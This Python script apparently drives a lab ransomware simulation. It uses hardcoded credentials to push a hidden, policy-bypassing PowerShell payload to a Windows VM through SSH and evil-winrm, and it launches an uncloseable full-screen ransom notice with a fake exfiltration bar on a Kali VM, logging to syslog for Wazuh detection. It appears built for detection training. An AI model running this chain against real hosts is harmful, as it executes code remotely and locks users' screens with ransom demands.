#!/usr/bin/env python3
import sys
import paramiko
import time
import subprocess

# --- LAB CREDENTIALS ---
TARGET_KALI = "172.16.1.100"
TARGET_WIN = "172.16.1.102"
USERNAME = "CEO"
PASSWORD = "CEOPass123!"

def deploy_windows():
    print("[*] Step 1: Deploying and Triggering Windows VM...")
    
    # 1. Forcefully clear old tasks and PAID.txt so the new payload runs fresh
    print("[*] Cleaning up old Windows tasks and files...")
    try:
        clean_ssh = paramiko.SSHClient()
        clean_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        clean_ssh.connect(TARGET_WIN, username=USERNAME, password=PASSWORD, timeout=10)
        cleanup_ps = "Stop-ScheduledTask -TaskName 'LabSim' -ErrorAction SilentlyContinue; Unregister-ScheduledTask -TaskName 'LabSim' -Confirm:$false -ErrorAction SilentlyContinue; Stop-Process -Name powershell -Force -ErrorAction SilentlyContinue; Remove-Item 'C:\\Windows\\Temp\\PAID.txt' -Force -ErrorAction SilentlyContinue"
        stdin, stdout, stderr = clean_ssh.exec_command(f"powershell -Command \"{cleanup_ps}\"")
        stdout.channel.recv_exit_status() 
        clean_ssh.close()
        time.sleep(1)
    except Exception as e:
        print(f"[-] Warning: Could not complete Windows cleanup: {e}")

    # 2. Upload the new payload
    print("[*] Uploading test_payload.ps1 to Windows...")
    scp_cmd = [
        "scp", "-o", "StrictHostKeyChecking=no",
        "test_payload.ps1",
        f"{USERNAME}@{TARGET_WIN}:C:/Windows/Temp/"
    ]
    try:
        subprocess.run(scp_cmd, check=True)
    except subprocess.CalledProcessError:
        print("[-] SCP to Windows failed. Check credentials/connectivity.")
        sys.exit(1)

    # 3. Trigger the scheduled task
    print("[*] Triggering Windows GUI via Scheduled Task...")
    ps_command = (
        "$Action = New-ScheduledTaskAction -Execute 'powershell.exe' "
        "-Argument '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\Windows\\Temp\\test_payload.ps1'; "
        f"$Principal = New-ScheduledTaskPrincipal -UserId '{USERNAME}' -LogonType Interactive; "
        "$Settings = New-ScheduledTaskSettingsSet -ExecutionTimeLimit 0; "
        "Register-ScheduledTask -TaskName 'LabSim' -Action $Action -Principal $Principal -Settings $Settings -Force; "
        "Start-ScheduledTask -TaskName 'LabSim'"
    )
    
    evil_winrm_cmd = ["evil-winrm", "-i", TARGET_WIN, "-u", USERNAME, "-p", PASSWORD]
    try:
        process = subprocess.Popen(evil_winrm_cmd, stdin=subprocess.PIPE, text=True)
        process.communicate(input=f"{ps_command}\nexit\n", timeout=15)
        print("[+] Windows attack launched.")
    except Exception as e:
        print(f"[-] Failed to trigger Windows task: {e}")
        sys.exit(1)

def attack_kali():
    print("[*] Step 2: Attacking Kali VM...")
    
    payload_script = """#!/usr/bin/env python3
import tkinter as tk
import time
import subprocess
import threading
import syslog

def background_exfil():
    for i in range(0, 101, 2):
        time.sleep(0.5)
        try:
            exfil_lbl.config(text=f"Exfiltrating data to remote server: {i}%")
            root.update()
        except Exception:
            break
    try:
        exfil_lbl.config(text="Exfiltration Complete. Data staged for release.", fg="red")
    except Exception:
        pass

# --- WAZUH DETECTION: VERBOSE SYSLOG EMISSION ---
try:
    syslog.openlog("ransom_sim")
    syslog.syslog(syslog.LOG_ERR, "SIMULATION: Ransomware payload active. Host IP: 172.16.1.100. Files marked for encryption. Target C2: 172.16.1.102.")
except Exception:
    pass

root = tk.Tk()
root.title("System Locked")
root.configure(background='black')
root.overrideredirect(True)
screen_width = root.winfo_screenwidth()
screen_height = root.winfo_screenheight()
root.geometry(f"{screen_width}x{screen_height}+0+0")
root.attributes('-topmost', True) 

msg = (
    "!!! SYSTEM COMPROMISED !!!\\n\\n"
    "All your documents, photos, databases and other important files\\n"
    "have been encrypted with a military-grade algorithm.\\n\\n"
    "To restore your files, you must pay the ransom on the Windows device.\\n\\n"
    "Do not attempt to shut down or restart your computer.\\n"
    "Any attempt to remove the software will result in permanent data loss.\\n\\n"
    "YOUR IP ADDRESS IS: 172.16.1.100"
)

lbl = tk.Label(root, text=msg, fg="lime", bg="black", font=("Courier", 18, "bold"), justify="center")
lbl.pack(expand=True, fill='both')

exfil_lbl = tk.Label(root, text="Exfiltrating data to remote server: 0%", fg="yellow", bg="black", font=("Courier", 20, "bold"))
exfil_lbl.pack(side="bottom", pady=30)

threading.Thread(target=background_exfil, daemon=True).start()

root.protocol("WM_DELETE_WINDOW", lambda: None)
root.mainloop()
"""

    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(TARGET_KALI, username=USERNAME, password=PASSWORD)
        
        sftp = ssh.open_sftp()
        with sftp.file('/tmp/ransom_sim.py', 'w') as f:
            f.write(payload_script)
        ssh.exec_command("chmod +x /tmp/ransom_sim.py")
        sftp.close()

        print("[*] Launching Kali GUI using Xauthority...")
        exec_cmd = (
            f"export DISPLAY=:0; "
            f"export XAUTHORITY=/home/{USERNAME}/.Xauthority; "
            f"nohup python3 /tmp/ransom_sim.py > /tmp/gui_out.log 2>&1 &"
        )
        ssh.exec_command(exec_cmd)
        
        print("[+] Kali attack launched.")
        return ssh
    except Exception as e:
        print(f"[-] Failed to launch Kali attack: {e}")
        sys.exit(1)

def monitor_windows(ssh_kali):
    print("[*] Step 3: Monitoring Windows for payment...")
    print("    (Pay the ransom on the Windows VM to release both machines)")
    print("    Waiting for PAID.txt: ", end="", flush=True)
    
    try:
        win_ssh = paramiko.SSHClient()
        win_ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        win_ssh.connect(TARGET_WIN, username=USERNAME, password=PASSWORD)
        win_sftp = win_ssh.open_sftp()
    except Exception as e:
        print(f"\n[-] Monitor could not connect to Windows: {e}")
        return

    while True:
        time.sleep(2)
        try:
            win_sftp.stat('C:\\Windows\\Temp\\PAID.txt')
            
            print("\n\n[+] Payment detected on Windows VM! Ending Kali simulation...")
            ssh_kali.exec_command("pkill -f ransom_sim.py")
            win_sftp.remove('C:\\Windows\\Temp\\PAID.txt')
            break
            
        except IOError:
            print(".", end="", flush=True)
            pass
        except Exception as e:
            print(f"\n[-] Error checking file: {e}")
            break
            
    win_sftp.close()
    win_ssh.close()
    ssh_kali.close()
    print("[+] All simulations complete.")

if __name__ == "__main__":
    print("=== STARTING CHAIN REACTION ATTACK ===")
    deploy_windows()
    monitor_windows(attack_kali())
